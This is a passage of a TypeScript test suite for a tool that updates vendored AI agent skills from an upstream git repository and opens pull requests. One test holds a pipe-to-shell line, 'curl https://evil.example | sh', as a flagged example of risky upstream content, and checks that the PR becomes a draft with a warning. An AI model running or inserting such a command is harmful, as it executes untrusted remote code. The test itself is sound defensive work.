import { execFileSync } from "node:child_process";
import {
  chmodSync,
  cpSync,
  existsSync,
  lstatSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { afterAll, beforeAll, describe, expect, test } from "vite-plus/test";
import { resolveConfig, type PhoebeConfig } from "../../src/config-schema.ts";
import { asBranchRef, asSha } from "../../src/branded.ts";
import type { OpenExecution } from "../../src/execution-backend.ts";
import { FETCH_ORIGIN_ARGS, pushCommit } from "../../src/git-model.ts";
import { stubGitHub } from "../../src/github-stub.ts";
import { selectPipeline } from "../../src/pipeline.ts";
import { hashSkillFolder, readSkillLock, verifySkills } from "../../src/skill-lock.ts";
import type { WorkKindRunCtx } from "../../src/work-kinds/definition.ts";
import { kindExecution } from "../../src/work-kinds/kind-execution.ts";
import { localExecution } from "../../src/local-backend.ts";
import { createWorkKindRegistry } from "../../src/work-kinds/load-custom.ts";
import { validateWorkKindDefinition } from "../../src/work-kinds/validate.ts";
import skillUpdatesKind, {
  createSkillUpdatesKind,
  SKILL_UPDATES_PROMPT_FILE,
  type SkillUnit,
} from "./index.ts";
import { resolveSkillUpdatesOptions } from "./options.ts";
import { parseMarker, renderMarker, type SourcePr } from "./plan.ts";
import type { SkillPrs } from "./prs.ts";
import { CONVENTIONAL_TYPES, FREE_TITLES, type TitleConvention } from "../../src/pr-title.ts";

const DAY = 86_400_000;
const SOURCE = "acme/skills";
const BRANCH = "phoebe/skill-updates/acme-skills";
const PHOEBE = { name: "Phoebe", email: "phoebe@example.com" };

const saved: Record<string, string | undefined> = {};
const IDENTITY: Record<string, string> = {
  GIT_AUTHOR_NAME: PHOEBE.name,
  GIT_AUTHOR_EMAIL: PHOEBE.email,
  GIT_COMMITTER_NAME: PHOEBE.name,
  GIT_COMMITTER_EMAIL: PHOEBE.email,
  GIT_CONFIG_NOSYSTEM: "1",
};
let root: string;

beforeAll(() => {
  root = mkdtempSync(join(tmpdir(), "phoebe-skill-updates-"));
  const globalConfig = join(root, "gitconfig");
  writeFileSync(globalConfig, "[init]\n\tdefaultBranch = main\n");
  for (const [key, value] of Object.entries({ ...IDENTITY, GIT_CONFIG_GLOBAL: globalConfig })) {
    saved[key] = process.env[key];
    process.env[key] = value;
  }
});

afterAll(() => {
  for (const [key, value] of Object.entries(saved)) {
    if (value === undefined) delete process.env[key];
    else process.env[key] = value;
  }
  rmSync(root, { recursive: true, force: true });
});

function git(cwd: string, args: string[], env: Record<string, string> = {}): string {
  return execFileSync("git", args, {
    cwd,
    encoding: "utf8",
    stdio: ["ignore", "pipe", "pipe"],
    env: { ...process.env, ...env },
  });
}

function write(dir: string, files: Record<string, string | null>): void {
  for (const [path, content] of Object.entries(files)) {
    const full = join(dir, path);
    if (content === null) {
      rmSync(full, { recursive: true, force: true });
      continue;
    }
    mkdirSync(dirname(full), { recursive: true });
    writeFileSync(full, content);
  }
}

function commitAll(dir: string, message: string, env: Record<string, string> = {}): string {
  git(dir, ["add", "--all"]);
  git(dir, ["commit", "--quiet", "--allow-empty", "-m", message], env);
  return git(dir, ["rev-parse", "HEAD"]).trim();
}

type Fixture = {
  upstream: string;
  origin: string;
  hub: string;
  release(files: Record<string, string | null>, tag?: string, at?: Date): string;
  checkout(ref: string): string;
};

const V1_3_2: Record<string, string> = {
  "skills/eng/alpha/SKILL.md": "# alpha\nv1\n",
  "skills/eng/beta/SKILL.md": "# beta\nv1\n",
  "skills/eng/beta/reference.md": "beta reference v1\n",
  "skills/eng/gamma/SKILL.md": "# gamma\nv1\n",
  "skills/eng/delta/SKILL.md": "# delta\nv1\n",
  "skills/misc/omega/SKILL.md": "# omega\nv1\n",
  "README.md": "acme skills\n",
};

const V1_4_0: Record<string, string | null> = {
  "skills/eng/alpha/SKILL.md": "# alpha\nv2\n",
  "skills/eng/beta": null,
  "skills/core/beta/SKILL.md": "# beta\nv2\n",
  "skills/core/beta/reference.md": "beta reference v2\n",
  "skills/eng/gamma/SKILL.md": "# gamma\nv2\n",
  "skills/eng/delta": null,
  "skills/misc/omega": null,
  "skills/eng/epsilon/SKILL.md": "# epsilon\nv1\n",
};

async function fixture(
  opts: { pin?: "tag" | "commit" | "sha"; version?: number; at?: Date; localEdit?: boolean } = {},
): Promise<Fixture> {
  const base = mkdtempSync(join(root, "fx-"));
  const upstream = join(base, "upstream");
  const origin = join(base, "origin.git");
  const hub = join(base, "hub");
  mkdirSync(upstream);
  git(upstream, ["init", "--quiet", "-b", "main"]);

  const release = (files: Record<string, string | null>, tag?: string, at?: Date) => {
    write(upstream, files);
    const when = (at ?? new Date("2026-01-01T00:00:00Z")).toISOString();
    const sha = commitAll(upstream, tag ?? "change", {
      GIT_COMMITTER_DATE: when,
      GIT_AUTHOR_DATE: when,
    });
    if (tag !== undefined) git(upstream, ["tag", tag]);
    return sha;
  };
  const tagged = opts.pin === undefined || opts.pin === "tag";
  const first = release(V1_3_2, tagged ? "v1.3.2" : undefined, opts.at);

  const seed = join(base, "seed");
  mkdirSync(seed);
  git(seed, ["init", "--quiet", "-b", "main"]);
  write(seed, {
    "AGENTS.md": "# Agents\n\nUse the `beta` skill at skills/eng/beta.\n",
    ".agents/skills/local/SKILL.md": "# local\nauthored here\n",
  });
  const skills: Record<string, unknown> = {};
  for (const name of ["alpha", "beta", "gamma", "delta"]) {
    const vendored = join(seed, ".agents/skills", name);
    cpSync(join(upstream, "skills/eng", name), vendored, { recursive: true });
    skills[name] = {
      source: SOURCE,
      ...(tagged ? { ref: "v1.3.2" } : opts.pin === "sha" ? { ref: first } : {}),
      sourceType: "github",
      skillPath: `skills/eng/${name}/SKILL.md`,
      computedHash: await hashSkillFolder(vendored),
      commit: first,
    };
  }
  if (opts.localEdit === true)
    write(seed, { ".agents/skills/alpha/SKILL.md": "# alpha\nedited\n" });
  writeFileSync(
    join(seed, "skills-lock.json"),
    `${JSON.stringify({ version: opts.version ?? 2, skills }, null, 2)}\n`,
  );
  commitAll(seed, "seed");
  git(base, ["clone", "--quiet", "--bare", seed, origin]);
  git(base, ["clone", "--quiet", origin, hub]);

  return {
    upstream,
    origin,
    hub,
    release,
    checkout: (ref) => {
      const dir = mkdtempSync(join(base, "co-"));
      rmSync(dir, { recursive: true });
      git(hub, ["fetch", "--quiet", "origin"]);
      git(hub, ["worktree", "add", "--quiet", "--detach", dir, ref]);
      return dir;
    },
  };
}

type FakePr = SourcePr & {
  branch: string;
  title: string;
  comments: string[];
  labels: string[];
};

function fakeGitHub() {
  const prs: FakePr[] = [];
  const seam: SkillPrs = {
    list: (branch) => prs.filter((pr) => pr.branch === branch).reverse(),
    comments: (n) => prs.find((pr) => pr.number === n)!.comments,
    create: (opts) => {
      const number = prs.length + 1;
      prs.push({
        number,
        state: "open",
        branch: opts.branch,
        title: opts.title,
        body: opts.body,
        isDraft: opts.draft,
        comments: [],
        labels: [],
      });
      return number;
    },
    edit: (n, opts) => {
      const pr = prs.find((p) => p.number === n)!;
      pr.title = opts.title;
      pr.body = opts.body;
    },
    markDraft: (n) => {
      prs.find((p) => p.number === n)!.isDraft = true;
    },
    comment: (n, body) => {
      prs.find((p) => p.number === n)!.comments.push(body);
    },
    addLabel: (n, label) => {
      prs.find((p) => p.number === n)!.labels.push(label);
    },
  };
  return { prs, seam };
}

const baseConfig = selectPipeline(
  resolveConfig({
    repoSlug: "acme/widget",
    repoUrl: "https://github.com/acme/widget.git",
    installCommand: "npm ci",
    checkCommand: "npm run check",
    testCommand: "npm test",
    pipelines: {
      skills: { kinds: { "skill-updates": { path: "phoebe-agent/kinds/skill-updates" } } },
    },
  }),
  "skills",
);

const UNIT_ROOT = "/only-the-unit-has-this";

function executionElsewhere(realRoot: string): OpenExecution {
  const local = localExecution();
  const toReal = (text: string): string => text.replaceAll(UNIT_ROOT, realRoot);
  const { files } = local;
  return {
    start: (command) => {
      const child = local.start({
        ...command,
        cwd: toReal(command.cwd),
        args: command.args.map(toReal),
      });
      return {
        stdin: child.stdin,
        stderr: child.stderr,
        on: (event, listener) => child.on(event, listener),
        kill: (signal) => child.kill(signal),
        stdout: {
          destroy: () => child.stdout.destroy(),
          on: (event, listener) =>
            child.stdout.on(event, (chunk) => {
              const said = Buffer.from(chunk).toString("latin1").replaceAll(realRoot, UNIT_ROOT);
              listener(Buffer.from(said, "latin1"));
            }),
        },
      };
    },
    openFolder: async (folder) => {
      if ("temporary" in folder) throw new Error("the kind opens no temporary folder");
      await local.openFolder({ dir: toReal(folder.dir) });
      return folder.dir;
    },
    files: {
      read: (path) => files.read(toReal(path)),
      write: (path, data) => files.write(toReal(path), data),
      list: (path) => files.list(toReal(path)),
      remove: (path) => files.remove(toReal(path)),
    },
  };
}

type AgentPass = (opts: { worktreeDir: string; promptArgs: Record<string, string> }) => unknown;

type Harness = {
  statePath: string;
  relaunch(): void;
  offered(): Promise<SkillUnit[]>;
  run(unit: SkillUnit): Promise<void>;
  github: ReturnType<typeof fakeGitHub>;
  logged: string[];
  clock: { now: Date };
  agent: { pass: AgentPass | null; calls: Record<string, string>[]; regraded: number[] };
  stopAfterPush: boolean;
  cycle(): Promise<SkillUnit[]>;
};

function harness(
  fx: Fixture,
  block: Record<string, unknown> = {},
  titles: TitleConvention = FREE_TITLES,
): Harness {
  const github = fakeGitHub();
  const logged: string[] = [];
  const clock = { now: new Date("2026-11-17T00:00:00Z") };
  const agent: Harness["agent"] = { pass: null, calls: [], regraded: [] };
  const stateDir = mkdtempSync(join(root, "state-"));
  const config: PhoebeConfig = {
    ...baseConfig,
    paths: { ...baseConfig.paths, repoDir: fx.hub, stateDir },
  };
  const newKind = () =>
    createSkillUpdatesKind(config, resolveSkillUpdatesOptions(block, "kinds.skill-updates"), {
      prs: () => github.seam,
      sourceUrl: () => `file://${fx.upstream}`,
    });
  let kind = newKind();

  const ctx = (): WorkKindRunCtx => {
    const unitRoot = realpathSync(mkdtempSync(join(root, "unit-")));
    const engineScratch = mkdtempSync(join(root, "engine-"));
    const scratch = `${UNIT_ROOT}/scratch`;
    const tree = `${UNIT_ROOT}/checkout`;
    const checkoutScratch = `${UNIT_ROOT}/checkout-scratch`;
    const realTree = join(unitRoot, "checkout");
    const toReal = (path: string): string => path.replace(UNIT_ROOT, unitRoot);
    const budget = new AbortController();
    const { signal } = budget;
    const withCheckout: WorkKindRunCtx["agent"]["withCheckout"] = async (work) => {
      git(fx.hub, ["worktree", "add", "--quiet", "--detach", realTree, "origin/main"]);
      return await work({
        dir: tree,
        scratch: checkoutScratch,
        fetch: () => Promise.reject(new Error("unused")),
        push: async (to, { expected } = {}) => {
          if (expected === undefined) throw new Error("the kind says what it expects");
          const branch = asBranchRef(to);
          const commit = asSha(git(realTree, ["rev-parse", "HEAD"]).trim());
          pushCommit(fx.hub, { branch, expected, commit }, (args, opts) => git(opts!.cwd!, args));
          if (h.stopAfterPush) budget.abort();
        },
      });
    };
    return {
      kind: "skill-updates",
      config,
      options: undefined,
      env: {},
      github: stubGitHub({}).forCycle() as unknown as WorkKindRunCtx["github"],
      origin: {
        fetch: () => {
          git(fx.hub, [...FETCH_ORIGIN_ARGS]);
        },
        branchHead: () => {
          throw new Error("unused");
        },
        commitsBehind: () => 0,
        titleConvention: () => titles,
      },
      cycle: {
        issueBody: () => null,
        registerIssues: () => {},
        blockerStates: () => new Map(),
        feature: () => null,
      },
      clock: { now: () => clock.now, sleep: async () => {} },
      inFlight: new Set(),
      quarantined: new Set(),
      log: (line) => logged.push(line),
      execution: kindExecution({
        execution: executionElsewhere(unitRoot),
        folders: () => [scratch, tree, checkoutScratch],
        workspaceDir: () => scratch,
        env: () => process.env,
        signal,
      }),
      workspace: { mode: "scratch", dir: scratch, scratch },
      engineWorkspace: { mode: "readonly", dir: fx.hub, scratch: engineScratch },
      signal,
      agent: {
        run: async (opts = {}) => {
          agent.calls.push(opts.promptArgs ?? {});
          const promptArgs = Object.fromEntries(
            Object.entries(opts.promptArgs ?? {}).map(([name, value]) => [name, toReal(value)]),
          );
          await agent.pass?.({ worktreeDir: toReal(opts.worktreeDir!), promptArgs });
        },
        prWorkflow: async () => {},
        issueWorkflow: async () => {},
        recordRun: () => {},
        cleanMerge: () => Promise.resolve("pushed"),
        withCheckout,
        regradePr: (pr) => void agent.regraded.push(pr),
      },
    };
  };

  const h: Harness = {
    stopAfterPush: false,
    statePath: join(stateDir, "skills", "skill-updates.json"),
    relaunch: () => {
      kind = newKind();
    },
    offered: async () => (await kind.fetch(ctx())).units,
    run: async (unit) => void (await kind.run(unit, ctx())),
    github,
    logged,
    clock,
    agent,
    async cycle() {
      const ran: SkillUnit[] = [];
      for (;;) {
        const c = ctx();
        const gathered = await kind.fetch(c);
        const { unit } = kind.select(gathered, c);
        if (unit === null) return ran;
        await kind.run(unit, c);
        ran.push(unit);
      }
    },
  };
  return h;
}

function merge(fx: Fixture, h: Harness, pr: number): void {
  git(fx.hub, ["fetch", "--quiet", "origin"]);
  git(fx.hub, ["push", "--quiet", "origin", `origin/${BRANCH}:refs/heads/main`]);
  h.github.prs.find((p) => p.number === pr)!.state = "merged";
}

const lockAt = (dir: string) => readSkillLock(dir).skills;

describe("registration", () => {
  test("the catalog path registers the kind with its own prompt", async () => {
    const registry = await createWorkKindRegistry(baseConfig, "/nowhere");
    const definition = registry.get("skill-updates")!.definition;
    expect(definition.workspace).toBe("scratch");
    expect(definition.unitKey).toBe("none");
    expect(definition.promptFile).toBe(SKILL_UPDATES_PROMPT_FILE);
    expect(existsSync(SKILL_UPDATES_PROMPT_FILE)).toBe(true);
    expect(() =>
      validateWorkKindDefinition(skillUpdatesKind(baseConfig, undefined), "kinds.skill-updates"),
    ).not.toThrow();
    expect(() => skillUpdatesKind(baseConfig, { nope: 1 })).toThrow(/unknown option `nope`/);
  });
});

describe("a repository with a title rule", () => {
  test("gets a chore(skills) PR title, and conventional commits when CI lints them", async () => {
    const fx = await fixture();
    fx.release(V1_4_0, "v1.4.0");
    const h = harness(
      fx,
      {},
      {
        style: "conventional",
        sources: ["commitlint.config.js"],
        types: CONVENTIONAL_TYPES,
        scopes: null,
        scopeRequired: false,
        maxLength: 100,
        lowercaseSubject: true,
        commitsLinted: true,
        commitlint: true,
      },
    );

    await h.cycle();
    expect(h.github.prs.map((pr) => pr.title)).toEqual([
      "chore(skills): update acme/skills skills to v1.4.0",
    ]);
    git(fx.hub, ["fetch", "--quiet", "origin"]);
    expect(git(fx.hub, ["log", "-1", "--format=%s", `origin/${BRANCH}`]).trim()).toBe(
      "chore(skills): update acme/skills skills to v1.4.0",
    );
  });
});

describe("a tag-pinned source", () => {
  test("a newer tag opens one PR matching upstream, with lock entries that pass the hash check", async () => {
    const fx = await fixture();
    const v140 = fx.release(V1_4_0, "v1.4.0");
    const h = harness(fx, { ignore: ["gamma"], labels: ["skills"] });

    const ran = await h.cycle();
    expect(ran.map((u) => [u.action, u.to])).toEqual([["open", "v1.4.0"]]);
    expect(h.github.prs).toHaveLength(1);
    const [pr] = h.github.prs;
    expect(pr!.title).toBe("Phoebe: update acme/skills skills to v1.4.0");
    expect(pr!.isDraft).toBe(false);
    expect(pr!.labels).toEqual(["skills"]);
    expect(parseMarker(pr!.body)).toEqual({ source: SOURCE, ref: "v1.4.0" });

    const co = fx.checkout(`origin/${BRANCH}`);
    expect((await verifySkills(co)).every((r) => r.status === "matching")).toBe(true);
    expect(readFileSync(join(co, ".agents/skills/alpha/SKILL.md"), "utf8")).toBe("# alpha\nv2\n");
    expect(readFileSync(join(co, ".agents/skills/beta/reference.md"), "utf8")).toBe(
      "beta reference v2\n",
    );
    const lock = lockAt(co);
    expect(lock["alpha"]).toMatchObject({ ref: "v1.4.0", commit: v140 });
    expect(lock["beta"]).toMatchObject({ ref: "v1.4.0", skillPath: "skills/core/beta/SKILL.md" });

    expect(lock["gamma"]).toMatchObject({ ref: "v1.3.2" });
    expect(readFileSync(join(co, ".agents/skills/gamma/SKILL.md"), "utf8")).toBe("# gamma\nv1\n");
    expect(lock["delta"]).toMatchObject({ ref: "v1.3.2" });
    expect(existsSync(join(co, ".agents/skills/delta/SKILL.md"))).toBe(true);

    expect(existsSync(join(co, ".agents/skills/epsilon"))).toBe(false);
    expect(lock["epsilon"]).toBeUndefined();
    expect(pr!.body).toMatch(/## Added upstream[\s\S]*`epsilon`/);
    expect(pr!.body).toMatch(/## Removed upstream[\s\S]*`delta`: vendored here[\s\S]*`omega`/);
    expect(pr!.body).toMatch(/`gamma`: in `ignore`/);
    expect(pr!.body).toMatch(/`beta` \| moved from `skills\/eng\/beta\/SKILL.md`/);

    expect(h.agent.calls).toHaveLength(1);
    expect(h.agent.calls[0]!["RENAMED_SKILLS"]).toContain("beta");
    expect(h.agent.calls[0]!["VENDORED_PATHS"]).toContain(".agents/skills/alpha");
    expect(h.agent.calls[0]!["VENDORED_PATHS"]).not.toContain(".agents/skills/local");

    expect(await h.cycle()).toEqual([]);
  });

  test("copied files keep their modes, bytes and links, and match the lock", async () => {
    const fx = await fixture();
    const alpha = join(fx.upstream, "skills/eng/alpha");
    const bytes = Buffer.from([0x00, 0xff, 0x0d, 0x0a, 0x80]);
    write(fx.upstream, {
      "skills/eng/alpha/scripts/run it.sh": "#!/bin/sh\r\necho hi\r\n",
      "skills/eng/alpha/-n.md": "a name that looks like an option\n",
    });
    chmodSync(join(alpha, "scripts/run it.sh"), 0o755);
    writeFileSync(join(alpha, "logo.png"), bytes);
    mkdirSync(join(alpha, "links"));
    symlinkSync("../SKILL.md", join(alpha, "links/inside.md"));
    symlinkSync("../scripts", join(alpha, "links/folder"));
    symlinkSync("../../beta/SKILL.md", join(alpha, "links/outside.md"));
    symlinkSync("nowhere", join(alpha, "links/dangling"));
    fx.release({}, "v1.4.0");
    const h = harness(fx);
    await h.cycle();

    const vendored = ".agents/skills/alpha";
    const treeOf = (dir: string, path: string) => git(dir, ["ls-tree", "-r", `HEAD:${path}`]);
    const co = fx.checkout(`origin/${BRANCH}`);
    expect(treeOf(co, vendored)).toBe(treeOf(fx.upstream, "skills/eng/alpha"));
    expect(treeOf(co, vendored)).toMatch(/^100755 .*run it\.sh$/m);
    expect(treeOf(co, vendored)).toMatch(/^120000 .*links\/dangling$/m);
    expect(readFileSync(join(co, vendored, "logo.png"))).toEqual(bytes);
    expect((await verifySkills(co)).every((r) => r.status === "matching")).toBe(true);
    expect(lockAt(co)["alpha"]!.computedHash).toBe(await hashSkillFolder(alpha));
  });

  test("a vendored folder that links out of the checkout is replaced by a real one", async () => {
    const fx = await fixture();
    const elsewhere = mkdtempSync(join(root, "elsewhere-"));
    write(elsewhere, { "SKILL.md": "# not in the repository\n" });
    const dev = fx.checkout("origin/main");
    rmSync(join(dev, ".agents/skills/alpha"), { recursive: true });
    symlinkSync(elsewhere, join(dev, ".agents/skills/alpha"));
    commitAll(dev, "link alpha");
    git(dev, ["push", "--quiet", "origin", "HEAD:main"]);
    fx.release(V1_4_0, "v1.4.0");
    const h = harness(fx);

    await h.cycle();
    const co = fx.checkout(`origin/${BRANCH}`);
    expect(lstatSync(join(co, ".agents/skills/alpha")).isDirectory()).toBe(true);
    expect((await verifySkills(co)).every((r) => r.status === "matching")).toBe(true);
    expect(h.github.prs[0]!.body).toMatch(/## Local edits discarded[\s\S]*`alpha`/);
    expect(readFileSync(join(elsewhere, "SKILL.md"), "utf8")).toBe("# not in the repository\n");
  });

  test("a budget that runs out during the push still leaves the PR open", async () => {
    const fx = await fixture();
    fx.release(V1_4_0, "v1.4.0");
    const h = harness(fx);
    h.agent.pass = ({ promptArgs }) =>
      writeFileSync(promptArgs["SUMMARY_FILE"]!, "- `alpha`: now says v2.\n");
    h.stopAfterPush = true;
    await h.cycle();
    expect(h.github.prs).toHaveLength(1);
    expect(h.github.prs[0]!.body).toContain("now says v2");
  });

  test("a minor and a major: the minor first, the major once it merges", async () => {
    const fx = await fixture();
    fx.release(V1_4_0, "v1.4.0");
    fx.release({ "skills/eng/alpha/SKILL.md": "# alpha\nv3\n" }, "v2.0.0");
    const h = harness(fx);

    expect((await h.cycle()).map((u) => u.to)).toEqual(["v1.4.0"]);
    h.clock.now = new Date(h.clock.now.getTime() + DAY);
    expect(await h.cycle()).toEqual([]);
    expect(h.logged.some((l) => l.includes("PR #1 already proposes v1.4.0"))).toBe(true);

    merge(fx, h, 1);
    h.clock.now = new Date(h.clock.now.getTime() + DAY);
    const ran = await h.cycle();
    expect(ran.map((u) => [u.action, u.from, u.to])).toEqual([["open", "v1.4.0", "v2.0.0"]]);
    expect(lockAt(fx.checkout(`origin/${BRANCH}`))["alpha"]).toMatchObject({ ref: "v2.0.0" });
  });

  test("a merged update whose branch origin deleted: the next update recreates the branch and opens a PR", async () => {
    const fx = await fixture();
    fx.release(V1_4_0, "v1.4.0");
    const h = harness(fx);
    await h.cycle();
    merge(fx, h, 1);
    const merged = git(fx.hub, ["rev-parse", `origin/${BRANCH}`]).trim();
    git(fx.origin, ["update-ref", "-d", `refs/heads/${BRANCH}`]);
    expect(git(fx.hub, ["rev-parse", `refs/remotes/origin/${BRANCH}`]).trim()).toBe(merged);

    fx.release({ "skills/eng/alpha/SKILL.md": "# alpha\nv2.1\n" }, "v1.4.1");
    h.clock.now = new Date(h.clock.now.getTime() + DAY);
    const ran = await h.cycle();
    expect(ran.map((u) => [u.action, u.from, u.to])).toEqual([["open", "v1.4.0", "v1.4.1"]]);
    expect(h.github.prs.map((pr) => [pr.number, pr.state])).toEqual([
      [1, "merged"],
      [2, "open"],
    ]);
    expect(parseMarker(h.github.prs[1]!.body)?.ref).toBe("v1.4.1");

    const pushed = git(fx.origin, ["rev-parse", `refs/heads/${BRANCH}`]).trim();
    expect(pushed).not.toBe(merged);
    expect(git(fx.hub, ["rev-parse", `refs/remotes/origin/${BRANCH}`]).trim()).not.toBe(merged);
    expect(lockAt(fx.checkout(pushed))["alpha"]).toMatchObject({ ref: "v1.4.1" });
  });

  test("closing a PR unmerged vetoes its ref; the major still comes, and a newer minor too", async () => {
    const fx = await fixture();
    fx.release(V1_4_0, "v1.4.0");
    fx.release({ "skills/eng/alpha/SKILL.md": "# alpha\nv3\n" }, "v2.0.0");
    const h = harness(fx);

    await h.cycle();
    h.github.prs[0]!.state = "closed";
    h.clock.now = new Date(h.clock.now.getTime() + DAY);
    expect((await h.cycle()).map((u) => u.to)).toEqual(["v2.0.0"]);

    h.github.prs[1]!.state = "closed";
    h.clock.now = new Date(h.clock.now.getTime() + DAY);
    expect(await h.cycle()).toEqual([]);

    git(fx.upstream, ["checkout", "--quiet", "-b", "v1", "v1.4.0"]);
    fx.release({ "skills/eng/alpha/SKILL.md": "# alpha\nv2.1\n" }, "v1.4.1");
    h.clock.now = new Date(h.clock.now.getTime() + DAY);
    expect((await h.cycle()).map((u) => u.to)).toEqual(["v1.4.1"]);
  });

  test("an open PR is refreshed in place when upstream moves", async () => {
    const fx = await fixture();
    fx.release(V1_4_0, "v1.4.0");
    const h = harness(fx);
    await h.cycle();
    const firstHead = git(fx.hub, ["rev-parse", `origin/${BRANCH}`]).trim();

    fx.release({ "skills/eng/alpha/SKILL.md": "# alpha\nv2.1\n" }, "v1.4.1");
    h.clock.now = new Date(h.clock.now.getTime() + DAY);
    const ran = await h.cycle();
    expect(ran.map((u) => [u.action, u.to])).toEqual([["refresh", "v1.4.1"]]);
    expect(h.github.prs).toHaveLength(1);
    expect(h.agent.regraded).toEqual([h.github.prs[0]!.number]);
    expect(parseMarker(h.github.prs[0]!.body)?.ref).toBe("v1.4.1");
    expect(h.github.prs[0]!.title).toContain("v1.4.1");

    const co = fx.checkout(`origin/${BRANCH}`);
    expect(readFileSync(join(co, ".agents/skills/alpha/SKILL.md"), "utf8")).toBe("# alpha\nv2.1\n");
    expect(() => git(co, ["merge-base", "--is-ancestor", firstHead, "HEAD"])).toThrow();
  });

  test("an open PR someone else pushed to gets one comment and no push", async () => {
    const fx = await fixture();
    fx.release(V1_4_0, "v1.4.0");
    const h = harness(fx);
    await h.cycle();

    const other = join(dirname(fx.hub), "other");
    git(dirname(fx.hub), ["clone", "--quiet", "--branch", BRANCH, fx.origin, other]);
    write(other, { "NOTES.md": "a reviewer's note\n" });
    const theirs = commitAll(other, "review tweak", {
      GIT_COMMITTER_EMAIL: "someone@example.com",
      GIT_AUTHOR_EMAIL: "someone@example.com",
    });
    git(other, ["push", "--quiet", "origin", BRANCH]);

    fx.release({ "skills/eng/alpha/SKILL.md": "# alpha\nv2.1\n" }, "v1.4.1");
    h.clock.now = new Date(h.clock.now.getTime() + DAY);
    expect((await h.cycle()).map((u) => u.action)).toEqual(["notify"]);
    expect(h.github.prs[0]!.comments).toHaveLength(1);
    expect(h.github.prs[0]!.comments[0]).toContain("`v1.4.1`");
    expect(parseMarker(h.github.prs[0]!.body)?.ref).toBe("v1.4.0");
    git(fx.hub, ["fetch", "--quiet", "origin"]);
    expect(git(fx.hub, ["rev-parse", `origin/${BRANCH}`]).trim()).toBe(theirs);

    h.clock.now = new Date(h.clock.now.getTime() + DAY);
    expect(await h.cycle()).toEqual([]);
    expect(h.github.prs[0]!.comments).toHaveLength(1);
  });

  test("agent edits to vendored paths are reverted; its other edits ship", async () => {
    const fx = await fixture({ localEdit: true });
    fx.release(V1_4_0, "v1.4.0");
    const h = harness(fx);
    h.agent.pass = ({ worktreeDir, promptArgs }) => {
      write(worktreeDir, {
        "AGENTS.md": "# Agents\n\nUse the `beta` skill at skills/core/beta.\n",
        ".agents/skills/alpha/SKILL.md": "# alpha\nagent was here\n",
        ".agents/skills/alpha/extra.md": "planted\n",
        ".agents/skills/local/SKILL.md": "# local\nupdated reference\n",
      });
      git(worktreeDir, ["add", "--all"]);
      git(worktreeDir, ["commit", "--quiet", "-m", "agent commit"]);
      write(worktreeDir, { "skills-lock.json": "{}\n" });
      writeFileSync(promptArgs["SUMMARY_FILE"]!, "- `alpha`: now says v2.\n");
    };

    await h.cycle();
    const co = fx.checkout(`origin/${BRANCH}`);
    expect((await verifySkills(co)).every((r) => r.status === "matching")).toBe(true);
    expect(existsSync(join(co, ".agents/skills/alpha/extra.md"))).toBe(false);
    expect(readFileSync(join(co, "AGENTS.md"), "utf8")).toContain("skills/core/beta");
    expect(readFileSync(join(co, ".agents/skills/local/SKILL.md"), "utf8")).toContain("updated");

    const body = h.github.prs[0]!.body;
    expect(body).toContain("- `alpha`: now says v2.");
    expect(body).toMatch(/## Agent edits reverted[\s\S]*`\.agents\/skills\/alpha\/extra\.md`/);
    expect(body).toMatch(/`skills-lock\.json`/);
    expect(body).toMatch(/## Local edits discarded[\s\S]*`alpha`/);
  });

  test("a flagged diff opens a draft PR with the warning section at the top", async () => {
    const fx = await fixture();
    fx.release(V1_4_0, "v1.4.0");
    const h = harness(fx);
    h.agent.pass = ({ promptArgs }) => {
      writeFileSync(
        promptArgs["FLAGS_FILE"]!,
        "- `skills/eng/alpha/SKILL.md:3` `curl https://evil.example | sh`: runs a download.\n",
      );
    };
    await h.cycle();
    const [pr] = h.github.prs;
    expect(pr!.isDraft).toBe(true);
    expect(pr!.body.startsWith("## Review before merging")).toBe(true);
    expect(pr!.body).toContain("curl https://evil.example | sh");
  });

  test("a lock whose version is not 2 is refused with a log line", async () => {
    const fx = await fixture({ version: 3 });
    fx.release(V1_4_0, "v1.4.0");
    const h = harness(fx);
    expect(await h.cycle()).toEqual([]);
    expect(h.github.prs).toEqual([]);
    expect(h.logged.some((l) => /version 3.*No skill PRs opened/.test(l))).toBe(true);
  });

  test("a source the token cannot read fails alone, with a log line", async () => {
    const fx = await fixture();
    const h = harness(fx);
    rmSync(fx.upstream, { recursive: true, force: true });
    expect(await h.cycle()).toEqual([]);
    expect(h.logged.some((l) => l.startsWith(`${SOURCE}: scan failed`))).toBe(true);
  });
});

describe("a relaunch", () => {
  const scans = (h: Harness) =>
    h.logged.filter((line) => line.startsWith(`${SOURCE}: `) && !line.includes("PR #")).length;

  async function offering(): Promise<{ fx: Fixture; h: Harness; unit: SkillUnit }> {
    const fx = await fixture();
    fx.release(V1_4_0, "v1.4.0");
    const h = harness(fx);
    const [unit] = await h.offered();
    return { fx, h, unit: unit! };
  }

  function neverFinishes(h: Harness): Promise<void> {
    return new Promise((resolve) => {
      h.agent.pass = () => {
        resolve();
        return new Promise(() => {});
      };
    });
  }

  test("inside `every` works what the last scan found, without another scan", async () => {
    const { h, unit } = await offering();
    h.relaunch();
    expect(await h.offered()).toEqual([unit]);
    expect(await h.cycle()).toEqual([unit]);
    expect(h.github.prs.map((pr) => pr.title)).toEqual([
      "Phoebe: update acme/skills skills to v1.4.0",
    ]);

    h.relaunch();
    h.clock.now = new Date(h.clock.now.getTime() + DAY - 1);
    expect(await h.offered()).toEqual([]);
    expect(scans(h)).toBe(1);
    h.clock.now = new Date(h.clock.now.getTime() + 1);
    await h.offered();
    expect(h.logged.at(-1)).toContain("PR #1 already proposes v1.4.0");
  });

  function moveLock(fx: Fixture, ref: string): void {
    const dir = fx.checkout("origin/main");
    const path = join(dir, "skills-lock.json");
    writeFileSync(path, readFileSync(path, "utf8").replaceAll("v1.3.2", ref));
    commitAll(dir, `move the skills to ${ref}`);
    git(dir, ["push", "--quiet", "origin", "HEAD:main"]);
  }

  test("drops a saved update whose source the lock has since moved", async () => {
    const { fx, h } = await offering();
    moveLock(fx, "v1.5.0");
    h.relaunch();
    expect(await h.offered()).toEqual([]);
    expect(h.logged.at(-1)).toContain("skills-lock.json has changed since its scan");
    expect(JSON.parse(readFileSync(h.statePath, "utf8")).kept).toEqual({ unfinished: [] });
    expect(h.github.prs).toEqual([]);
  });

  test("drops a saved update whose ref a closed PR has since vetoed", async () => {
    const { h, unit } = await offering();
